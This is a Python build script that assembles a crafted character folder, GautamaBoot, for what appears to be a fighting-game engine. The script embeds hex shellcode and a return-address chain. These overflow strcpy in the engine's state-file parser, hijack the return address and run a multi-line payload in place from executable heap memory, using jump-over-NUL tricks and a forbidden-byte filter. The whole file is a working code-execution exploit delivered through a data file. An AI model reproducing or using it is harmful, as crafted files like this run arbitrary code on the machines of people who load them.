#!/usr/bin/env python3
# build.py -- assemble the "GautamaBoot" folder character (in-place multi-line payload).
#
# GautamaBoot.st layout:
#   line 1      "[" + STAGE1 + "]"            -- the overflowing header
#   lines 2..4  payload lines, K = 3. Each line except the last ends in EB 01,
#               which jumps over the engine's NUL separator, so the payload runs
#               in place from the heap (the heap buffer is rwxp).
#
# Runtime: SCtrlParseState's strcpy overruns the return address; the chain lands on
# STAGE1 at group+112. STAGE1 reads the st-file TextParser handle from [esp+0xe0]
# (= group+336, the caller's arg0), takes lines[count-K] (+0x20 array, +0x24 count),
# sets ebp to it, and jumps there. The payload runs in place.
#
# The payload's logical bytes are payload.asm (nasm -f bin). This script only
# (a) splits them at instruction boundaries into K lines, (b) adds EB 01 at each
# break, and (c) patches the first jmp to the physical address of the code (line 2).
#
# Constraints: no byte may be 00 0a 0d 1a 3b (and no 5d in the header). A line must
# not start with '[' nor start/end with whitespace, and must be under 255 bytes.
#
# Requires only Python 3. Run:  python3 build.py   -> GautamaBoot/

import os

HERE = os.path.dirname(os.path.abspath(__file__))

K = 3   # number of payload lines; must equal `K equ` in stub.asm

# STAGE1: stub.asm (nasm -f bin), the header image.
STAGE1 = bytes.fromhex(
    "5374617465646566209090909090909090909090909090909090909090909090"
    "9090909090909090909090909090909090909090909090909090909090909090"
    "90909090909090909090909090909090909090909090909090909090348c0408"
    "a1332d08a1332d08a1332d08172823088d7424708b76708b5e208b462483e803"
    "8b2c83ffe5"
)
# STAGE2: payload.asm (nasm -f bin), the logical payload (contiguous).
STAGE2 = bytes.fromhex(
    "eb2b47617574616d61426f6f742f47617574616d612e64656658584761757461"
    "6d61426f6f742f322e6465665831c088451988452c8da42460fcffff89e38d45"
    "1b508d4502505089e1516a0353b840ca0808ffd083c40c53b8f0c60908ffd083"
    "c40431c050b860cb0908ffd031db31c0b0fccd80"
)

FORBIDDEN_ANY = {0x00, 0x0a, 0x0d, 0x1a, 0x3b}   # strcpy / line / comment
FORBIDDEN_HDR = FORBIDDEN_ANY | {0x5d}            # also no ']' in the header
WS = {0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x20}          # TP trims these at line ends
JUMP_OVER_NUL = b"\xeb\x01"                        # jmp +1 skips the NUL separator

# Logical split points. Each must be an instruction boundary (checked with objdump).
# line 1: jmp + names + term slots      0..44
# line 2: code up to "add esp,0xc"       45..83   (code starts at 45)
# line 3: rest                          84..115
SPLITS = [0, 45, 84, len(STAGE2)]
assert len(SPLITS) - 1 == K, "K must equal the number of payload lines"

CODE_OFF = 45        # logical offset of the code (jmp target)
TERM1_OFF, NAME2_OFF, TERM2_OFF = 25, 27, 44


def check_logical():
    s2 = STAGE2
    assert s2[0:2] == b"\xeb\x2b", "jmp short code (logical 2B) at 0"
    assert s2[2:2 + 23] == b"GautamaBoot/Gautama.def", "name1 position"
    assert s2[TERM1_OFF:TERM1_OFF + 1] == b"X", "term1 placeholder"
    assert s2[NAME2_OFF:NAME2_OFF + 17] == b"GautamaBoot/2.def", "name2 position"
    assert s2[TERM2_OFF:TERM2_OFF + 1] == b"X", "term2 placeholder"
    assert s2[CODE_OFF:CODE_OFF + 2] == b"\x31\xc0", "code at 45"
    # every ebp-relative access is inside line 1 (ebp = line 1 start)
    assert b"\x88\x45\x19" in s2 and b"\x88\x45\x2c" in s2, "term displacements"
    assert b"\x8d\x45\x1b" in s2 and b"\x8d\x45\x02" in s2, "name displacements"
    bad = [i for i, b in enumerate(s2) if b in FORBIDDEN_ANY or b == 0x5d]
    assert not bad, "forbidden byte(s) in STAGE2 at %r" % bad
    assert SPLITS[1] == CODE_OFF, "line 2 must start at the code"


def build_lines():
    check_logical()
    # physical payload lines: logical chunk, plus EB 01 on every line but the last
    lines = []
    for k in range(K):
        a, b = SPLITS[k], SPLITS[k + 1]
        chunk = STAGE2[a:b]
        if k == 0:
            # the first jmp goes to the physical start of line 2:
            # line 1 is len(chunk)+2 bytes, then one NUL, so line 2 begins at len+3
            phys_line2 = (len(chunk) + len(JUMP_OVER_NUL)) + 1
            rel = phys_line2 - 2
            assert 1 <= rel <= 127, "jmp rel8 out of range"
            chunk = bytes([0xeb, rel]) + chunk[2:]
        if k < K - 1:
            chunk = chunk + JUMP_OVER_NUL
        lines.append(chunk)
    # checks on the physical lines
    for i, chunk in enumerate(lines):
        assert chunk[0] not in WS and chunk[-1] not in WS, "line %d ends are whitespace" % (i + 1)
        assert chunk[0] != 0x5b, "line %d starts with '['" % (i + 1)
        bad = [x for x in chunk if x in FORBIDDEN_ANY]
        assert not bad, "forbidden byte in payload line %d" % (i + 1)
        assert len(chunk) < 255, "line too long for fgets"
    # stream check: the NUL-separated file, executed through EB 01, must reproduce STAGE2
    logical = b""
    for i, chunk in enumerate(lines):
        body = chunk[:-2] if (i < K - 1) else chunk
        logical += body
    assert logical[2:] == STAGE2[2:], "logical stream differs from STAGE2"
    assert logical[0:2] == bytes([0xeb, lines[0][1]]), "patched jmp"
    return lines


def build_st():
    header = b"[" + STAGE1 + b"]"
    assert len(header) < 255, "header too long for fgets"
    assert not [x for x in STAGE1 if x in FORBIDDEN_HDR], "forbidden byte in STAGE1"
    assert STAGE1[0:9] == b"Statedef ", "keyword at offset 0"
    assert STAGE1[92:96] == b"\x34\x8c\x04\x08", "ret addr at 92"
    assert STAGE1[112:119] == bytes.fromhex("8d7424708b7670"), "tp read at entry"
    lines = build_lines()
    all_lines = [header] + lines
    return b"\n".join(all_lines) + b"\n", all_lines


def main():
    st, all_lines = build_st()
    def skel(name):
        return open(os.path.join(HERE, "skeleton", name), "rb").read()
    out = os.path.join(HERE, "GautamaBoot")
    os.makedirs(out, exist_ok=True)
    files = {
        "GautamaBoot.def": skel("GautamaBoot.def"),
        "GautamaBoot.st":  st,
        "2.sff":           skel("2.sff"),
        "Gautama.def":     skel("Gautama.def"),
        "Gautama.sff":     skel("Gautama.sff"),
        "2.def":           skel("2.def"),
    }
    for name, data in files.items():
        with open(os.path.join(out, name), "wb") as f:
            f.write(data)
    print("wrote self-contained folder char", out, "(%d files)" % len(files))
    print("GautamaBoot.st = %d bytes; header %d B; payload lines %s"
          % (len(st), len(all_lines[0]), [len(x) for x in all_lines[1:]]))


if __name__ == "__main__":
    main()
